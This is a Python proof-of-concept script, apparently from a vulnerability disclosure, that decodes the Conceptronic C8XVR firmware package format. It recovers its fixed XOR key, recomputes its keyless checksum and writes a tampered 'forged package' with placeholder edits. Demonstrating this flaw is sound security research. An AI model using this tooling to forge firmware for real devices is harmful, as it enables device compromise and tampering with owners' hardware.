#!/usr/bin/env python3
"""B10-09 / Conceptronic C8XVR V3.4.88 - decode and tamper the metadata of a digicap.dav update package.

usage: python3 -I davtool.py info   <workdir>            # workdir = output of unpack.py
       python3 -I davtool.py tamper <digicap.dav> <out.dav>

File order:  [header 108][CramFS #1][descriptor 404][header 108][CramFS #2][descriptor 404]

The package carries three kinds of "protection", none of which authenticates the vendor:
  * the 108-byte header is obfuscated with an unknown scheme (not touched here);
  * the metadata blobs `new_10.bin` (inside each CramFS) and `new_20.bin` (descriptor bodies) are XORed
    with a FIXED 8-byte key.  The key is not stored anywhere - it is simply the most frequent aligned
    8-byte word of the blob (zero plaintext ^ key), so it is recovered from the file itself below;
  * a descriptor holds name / offset / length in clear plus a 32-bit field that is the plain 16-bit
    byte sum of the obfuscated body (recomputed without any secret by `tamper`).
Nothing from the firmware is executed; `tamper` only writes <out.dav>.
"""
import collections
import hashlib
import struct
import sys
from pathlib import Path

CRAMFS_MAGIC = b'\x45\x3d\xcd\x28'
HDR = 108


def sha256(b):
    return hashlib.sha256(b).hexdigest()


def recover_key(blob, phase):
    """Most frequent 8-byte word of an 8-byte-phase aligned XOR-obfuscated blob = key (zero plaintext)."""
    words = collections.Counter()
    for i in range((-phase) % 8, len(blob) - 7, 8):
        words[blob[i:i + 8]] += 1
    (word, n), = words.most_common(1)
    return word, n, sum(words.values())


def dexor(blob, phase, key):
    return bytes(b ^ key[(phase + i) % 8] for i, b in enumerate(blob))


def fields(plain):
    """Non-zero 8-byte aligned runs of a decoded blob."""
    out, i = [], 0
    while i < len(plain):
        if plain[i]:
            j = i
            while j < len(plain) and plain[j]:
                j += 1
            a, e = i & ~7, (j + 7) & ~7
            out.append((a, plain[a:e].hex()))
            i = e
        else:
            i += 1
    return out


def layout(dav):
    """Return ([(cramfs_start, size)], [(gap_start, gap_end)])."""
    parts, pos = [], 0
    while True:
        pos = dav.find(CRAMFS_MAGIC, pos)
        if pos < 0:
            break
        size = struct.unpack('<I', dav[pos + 4:pos + 8])[0]
        if pos % 4 == 0 and dav[pos + 16:pos + 32] == b'Compressed ROMFS' and 0 < size <= len(dav) - pos:
            parts.append((pos, size))
            pos += size
        else:
            pos += 4
    gaps, prev = [], 0
    for start, size in parts:
        if start > prev:
            gaps.append((prev, start))
        prev = start + size
    if prev < len(dav):
        gaps.append((prev, len(dav)))
    return parts, gaps


def descriptors(dav, gaps):
    """Yield (block_start, block_end, base) for every 404-byte descriptor; base = start of the latest
    108-byte header (file start for the first one).  A 512-byte gap = descriptor + header copy."""
    base = 0
    for g0, g1 in gaps:
        if g0 == 0 and g1 == HDR:
            continue
        if g1 - g0 > 404:
            base = g1 - HDR
            yield g0, base, 0
        else:
            yield g0, g1, base


def cmd_info(work):
    dav = (work / 'digicap.dav').read_bytes()
    parts, gaps = layout(dav)
    print('$ python3 -I poc/davtool.py info <workdir>          # digicap.dav extracted from the vendor ZIP')
    print('digicap.dav: %d bytes, sha256 %s' % (len(dav), sha256(dav)))
    print('== layout: every byte of the file is accounted for, no signature-sized structure ==')
    for g0, g1 in gaps:
        tag = 'header (obfuscated, scheme unknown)' if g1 - g0 == HDR else 'descriptor + header copy'
        if g1 - g0 == 404:
            tag = 'descriptor (tail)'
        print('  [%#010x..%#010x) %10d  %s' % (g0, g1, g1 - g0, tag))
        if g1 - g0 == 512:
            print('  [%#010x..%#010x) %10d  %s' % (g1 - HDR, g1, HDR, 'header (2nd copy: %d of 108 bytes differ)'
                                                   % sum(a != b for a, b in zip(dav[g1 - HDR:g1], dav[:HDR]))))
    for n, (start, size) in enumerate(parts, 1):
        print('  [%#010x..%#010x) %10d  CramFS image %d' % (start, start + size, size, n))
    print('== descriptors: name/offset/length in clear, 360-byte body `new_20.bin` under fixed XOR ==')
    for g0, g1, base in descriptors(dav, gaps):
        blk = dav[g0:g1]
        name, off, ln, chk = blk[:32].rstrip(b'\0').decode('latin1'), *struct.unpack('<III', blk[32:44])
        body = blk[44:44 + ln]
        key, hits, total = recover_key(body, off % 8)
        print('  descriptor @%#x: name=%r off=%#x len=%d checksum=%#x' % (g0, name, off, ln, chk))
        print('     off is relative to the latest header @%#x -> %#x = its own body: %s' % (base, base + off, base + off == g0 + 44))
        print('     checksum == 16-bit byte sum of the obfuscated body (no key): %s' % ((chk & 0xffff) == sum(body) & 0xffff))
        print('     XOR key = most frequent aligned word (%d of %d): %s' % (hits, total, key.hex(' ')))
        for a, h in fields(dexor(body, off % 8, key)):
            print('     new_20.bin+%#05x: %s' % (a, ' '.join(h[i:i + 16] for i in range(0, len(h), 16))))
    print('== new_10.bin inside each CramFS: same fixed XOR key ==')
    for n in (1, 2):
        f = work / ('part%d' % n) / 'new_10.bin'
        if not f.exists():
            continue
        raw = f.read_bytes()
        key, hits, total = recover_key(raw, 0)
        print('  part%d/new_10.bin: %d bytes, XOR key from %d of %d words: %s' % (n, len(raw), hits, total, key.hex(' ')))
        for a, h in fields(dexor(raw, 0, key)):
            print('     +%#05x: %s' % (a, ' '.join(h[i:i + 16] for i in range(0, len(h), 16))))


def cmd_tamper(src, dst):
    orig = src.read_bytes()
    dav = bytearray(orig)
    parts, gaps = layout(bytes(dav))
    # [1] descriptor A: rewrite one decoded 16-byte field of `new_20.bin`, re-XOR, recompute checksum
    (g0, g1, base), = [(a, b, c) for a, b, c in descriptors(bytes(dav), gaps) if a == gaps[1][0]]
    off, ln, old_chk = struct.unpack('<III', bytes(dav[g0 + 32:g0 + 44]))
    key, _, _ = recover_key(bytes(dav[g0 + 44:g0 + 44 + ln]), off % 8)
    plain = bytearray(dexor(bytes(dav[g0 + 44:g0 + 44 + ln]), off % 8, key))
    new = bytes.fromhex('deadbeef00112233445566778899aabb')
    old = bytes(plain[0x148:0x158])
    plain[0x148:0x158] = new
    body = dexor(bytes(plain), off % 8, key)
    dav[g0 + 44:g0 + 44 + ln] = body
    new_chk = sum(body) & 0xffff
    struct.pack_into('<I', dav, g0 + 40, new_chk)
    chk = struct.unpack('<I', bytes(dav[g0 + 40:g0 + 44]))[0] & 0xffff
    print('[1] descriptor A @%#x: field new_20.bin+0x148 (fixed-XOR part)' % g0)
    print('    decoded before : %s' % old.hex())
    print('    decoded after  : %s' % new.hex())
    print('    checksum field : %#06x -> %#06x  (plain 16-bit byte sum, recomputed with no key: %s)'
          % (old_chk & 0xffff, chk, chk == new_chk))
    # [2] descriptor A: the name in clear text
    old_name = bytes(dav[g0:g0 + 32]).rstrip(b'\0')
    dav[g0:g0 + 32] = b'new_99.bin'.ljust(32, b'\0')
    print('[2] descriptor A: clear name %r -> %r' % (old_name, bytes(dav[g0:g0 + 32]).rstrip(b'\0')))
    # [3] one payload byte inside CramFS #2 (middle of the image, far away from the superblock)
    start, size = parts[1]
    p = start + size // 2
    old_b = dav[p]
    dav[p] = old_b ^ 0xff
    print('[3] CramFS #2 payload: byte @%#x %02x -> %02x (superblock and all descriptors untouched)'
          % (p, old_b, dav[p]))
    out = bytes(dav)
    n_diff = sum(a != b for a, b in zip(orig, out))
    print('[4] %d bytes differ from the vendor package; the two 108-byte headers and CramFS #1 are unchanged'
          % n_diff)
    print('forged package: %s (%d bytes, sha256 %s)' % (dst, len(out), sha256(out)))
    Path(dst).write_bytes(out)


def main():
    if len(sys.argv) == 3 and sys.argv[1] == 'info':
        return cmd_info(Path(sys.argv[2]))
    if len(sys.argv) == 4 and sys.argv[1] == 'tamper':
        return cmd_tamper(Path(sys.argv[2]), Path(sys.argv[3]))
    raise SystemExit(__doc__)


if __name__ == '__main__':
    sys.exit(main())
